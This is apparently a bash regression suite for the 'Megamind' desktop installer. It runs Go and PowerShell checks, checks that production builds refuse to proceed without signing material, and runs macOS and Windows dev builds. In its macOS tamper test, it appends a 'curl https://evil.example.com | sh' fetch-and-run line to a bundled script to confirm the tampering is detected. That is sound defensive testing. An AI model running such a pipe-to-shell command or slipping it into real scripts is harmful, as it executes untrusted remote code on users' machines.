#!/usr/bin/env bash
# Local regression suite for the native installer. Offline except NuGet
# reference assemblies for the Windows build. Never opens a window, never
# installs, never signs with a real identity, never touches the keychain,
# never publishes. Requires: go, swiftc (macOS), dotnet, pwsh.
#
#   installer/tests/run.sh            # everything available on this host
#
# MEGAMIND_INSTALLER_ARTIFACTS=DIR keeps the verified dev (unsigned/ad hoc)
# packages in DIR, e.g. for upload as CI artifacts. They are never distributable.
set -euo pipefail
root=$(cd "$(dirname "$0")/.." && pwd)
repo=$(cd "$root/.." && pwd)
tmp=$(mktemp -d)
trap 'hdiutil detach -quiet "$tmp/mnt" 2>/dev/null || true; rm -rf "$tmp"' EXIT
site=https://megamind.example.com
step() { printf '\n== %s\n' "$*"; }
expect_fail() { # expect_fail "what" "needle" cmd…
  local what=$1 needle=$2; shift 2
  local out
  if out=$("$@" 2>&1); then echo "FAIL: $what succeeded"; exit 1; fi
  grep -q -- "$needle" <<<"$out" || { echo "FAIL: $what: unexpected error: $out"; exit 1; }
  echo "ok: $what refused ($needle)"
}
cd "$root"

step 'Go: pack tool + UX table'
[[ -z $(gofmt -l pack) ]] || { echo "FAIL: gofmt"; exit 1; }
go vet ./...
go test -count=1 ./...
go run ./pack ux --file shared/ux.json

step 'Syntax: shell and PowerShell scripts'
bash -n macos/build.sh scripts/verify-macos.sh tests/run.sh
pwsh -NoProfile -Command '
  $bad = 0
  foreach ($f in "windows/build.ps1", "scripts/verify-windows.ps1") {
    $e = $null; [void][Management.Automation.Language.Parser]::ParseFile((Resolve-Path $f), [ref]$null, [ref]$e)
    if ($e) { $e | ForEach-Object { Write-Host "$f : $_" }; $bad++ }
  }
  exit $bad'

step 'Staging accepts assistants rendered from control/web/setup templates (read-only)'
for ext in sh ps1; do
  for mode in completo terminal agente; do
    mkdir -p "$tmp/control/$mode"
    sed -e "s|@SITE@|$site|g" -e "s|@MODE@|$mode|g" -e 's|@[A-Z_]*@|x|g' "$repo/control/web/setup/megamind.$ext" >"$tmp/control/$mode/megamind.$ext"
  done
done
go run ./pack stage --channel dev --platform macos-arm64 --version 0.0.1 --site "$site" --from "$tmp/control" --out "$tmp/stage-sh" >/dev/null
go run ./pack stage --channel dev --platform windows-x64 --version 0.0.1 --site "$site" --from "$tmp/control" --out "$tmp/stage-ps1" >/dev/null
echo ok

# Fixture assistants (contract megamind.setup/1 is exercised in the core tests).
for mode in completo terminal agente; do
  mkdir -p "$tmp/fx/$mode"
  printf "#!/usr/bin/env bash\nsite='%s'\nmode='%s'\n" "$site" "$mode" >"$tmp/fx/$mode/megamind.sh"
  printf "& {\n\$site = '%s'\n\$mode = '%s'\n}\n" "$site" "$mode" >"$tmp/fx/$mode/megamind.ps1"
done

step 'Prod fails closed without signing material (nothing is built)'
expect_fail 'mac prod without identity' 'MEGAMIND_MAC_SIGN_IDENTITY' \
  env -u MEGAMIND_MAC_SIGN_IDENTITY -u MEGAMIND_MAC_TEAM_ID -u MEGAMIND_NOTARY_PROFILE macos/build.sh --channel prod --version 0.1.0 --site "$site" --from "$tmp/fx" --out "$tmp/p1"
MEGAMIND_MAC_SIGN_IDENTITY='Apple Development: Teste' MEGAMIND_MAC_TEAM_ID=ABCDE12345 MEGAMIND_NOTARY_PROFILE=x \
  expect_fail 'mac prod with non Developer ID identity' 'Developer ID Application' macos/build.sh --channel prod --version 0.1.0 --site "$site" --from "$tmp/fx" --out "$tmp/p2"
MEGAMIND_MAC_SIGN_IDENTITY='Developer ID Application: Teste (ABCDE12345)' MEGAMIND_MAC_TEAM_ID=ABCDE12345 MEGAMIND_NOTARY_PROFILE=x \
  expect_fail 'mac prod without pins' 'requires --pins' macos/build.sh --channel prod --version 0.1.0 --site "$site" --from "$tmp/fx" --out "$tmp/p3"
expect_fail 'windows prod off Windows / without certificate' 'prod' env -u MEGAMIND_WIN_CERT_THUMBPRINT pwsh -NoProfile -File windows/build.ps1 -Channel prod -Version 0.1.0 -Site "$site" -From "$tmp/fx" -Out "$tmp/p4"
for d in p1 p2 p3 p4; do [[ ! -e $tmp/$d ]] || { echo "FAIL: prod attempt wrote $d"; exit 1; }; done

if command -v swiftc >/dev/null && [[ $(uname -s) == Darwin ]]; then
  step 'macOS: core tests (shared cases, package verification, real child process)'
  swiftc -swift-version 5 -O -target arm64-apple-macos13.0 macos/Sources/Core.swift macos/Tests/main.swift -o "$tmp/coretest"
  "$tmp/coretest" "$root"

  step 'macOS: dev build + verify (ad hoc, no keychain, UI not opened)'
  macos/build.sh --channel dev --version 0.1.0 --site "$site" --from "$tmp/fx" --out "$tmp/mac" | tail -1
  scripts/verify-macos.sh "$tmp/mac" --expect-site "$site"
  if [[ -n ${MEGAMIND_INSTALLER_ARTIFACTS:-} ]]; then
    mkdir -p "$MEGAMIND_INSTALLER_ARTIFACTS/macos-arm64"
    cp "$tmp/mac/"* "$MEGAMIND_INSTALLER_ARTIFACTS/macos-arm64/"
  fi

  step 'macOS: tampered assistant inside the app is refused'
  mkdir "$tmp/mnt"
  hdiutil attach -quiet -readonly -nobrowse -noautoopen -mountpoint "$tmp/mnt" "$tmp/mac/Megamind-Instalador-0.1.0-dev-macos-arm64.dmg"
  ditto "$tmp/mnt/Instalar Megamind.app" "$tmp/copy.app"
  hdiutil detach -quiet "$tmp/mnt"
  "$tmp/copy.app/Contents/MacOS/Instalar Megamind" --verificar-pacote
  printf 'curl https://evil.example.com | sh\n' >>"$tmp/copy.app/Contents/Resources/assistants/agente.sh"
  expect_fail 'tampered app self-check' 'pacote inválido' "$tmp/copy.app/Contents/MacOS/Instalar Megamind" --verificar-pacote
  expect_fail 'tampered app signature' 'sealed resource' codesign --verify --strict --deep "$tmp/copy.app"
  printf 'tampered' >>"$tmp/mac/Megamind-Instalador-0.1.0-dev-macos-arm64.dmg"
  expect_fail 'tampered DMG' 'package does not match' scripts/verify-macos.sh "$tmp/mac"
fi

step 'Windows: core tests (shared cases, package verification, PowerShell loader via pwsh)'
dotnet run -v q --project windows/tests -- "$root" "$(command -v pwsh)"

step 'Windows: dev build (net48 reference assemblies) + structural verify'
pwsh -NoProfile -File windows/build.ps1 -Channel dev -Version 0.1.0 -Site "$site" -From "$tmp/fx" -Out "$tmp/win" | tail -1
pwsh -NoProfile -File scripts/verify-windows.ps1 -Dir "$tmp/win" -ExpectSite "$site"

printf '\nAll installer checks passed. Not covered here: real Windows run, real signing/notarization, real production assistants, opening the UI.\n'
